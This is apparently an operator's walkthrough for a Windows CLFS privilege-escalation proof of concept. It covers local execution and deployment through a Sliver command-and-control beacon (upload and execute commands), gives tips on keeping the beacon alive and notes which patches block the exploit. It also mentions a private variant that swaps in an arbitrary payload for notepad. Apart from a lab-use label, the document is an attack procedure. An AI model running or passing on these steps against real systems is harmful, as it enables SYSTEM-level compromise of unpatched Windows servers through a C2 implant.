# POC - clfs-lpe v1.0 command walkthrough

> **LAB USE ONLY**. Verified twice on Windows Server 2022 (10.0.20348.587, zero
> hotfixes): Dec 1, 2026 (initial run) and Dec 8, 2026 (re-validation).

## 1. Local run (console on the target)

```cmd
cd /d C:\Users\Public\
copy <source>\clfs_eop.exe .
copy <source>\run_clfs_notepad.bat .
run_clfs_notepad.bat
```

Expected: a long progress stream ending after the token swap, and a **notepad.exe
window running as SYSTEM** (Task Manager → Details → User name = SYSTEM).

## 2. Deployment through a Sliver beacon (operator flow)

From the operator machine (the build host), with an active beacon:

```text
upload /path/to/clfs_eop.exe C:/Users/Public/clfs_eop.exe
upload /path/to/run_clfs_notepad.bat C:/Users/Public/run_clfs_notepad.bat
execute cmd /c C:/Users/Public/run_clfs_notepad.bat
```

Sliver console notes:

- Always use **forward-slash paths** - the console eats backslashes.
- The `.bat` wrapper keeps the proven invocation (`1208 1`) intact; passing long
  argument lines through the console is where paths get mangled.
- `execute cmd /c ...` runs the exploit in its own process tree - the beacon is not
  affected by a failed or crashing trigger.

## 3. Verify

Console on the target: Task Manager → Details → `notepad.exe` → User name = SYSTEM.

## 4. Failure modes observed

| Symptom | Meaning |
|---|---|
| `[!]` lines ending the stream early, no swap | patch level: a build with KB5022780+ closes this path - the finding is that hardening holds |
| Process dies mid-stream | trigger crash - rerun once; the tested environment survived re-runs |
| `notepad.exe` spawns as the logged-in user instead of SYSTEM | token swap missed - check the offset argument for the exact build |

## 5. Variant payload

The build here spawns notepad.exe as the SYSTEM proof. For a deployment variant
(spawning a payload process instead), rebuild with the payload-swap patch - that
variant stays in the private bundle, never in a public release.
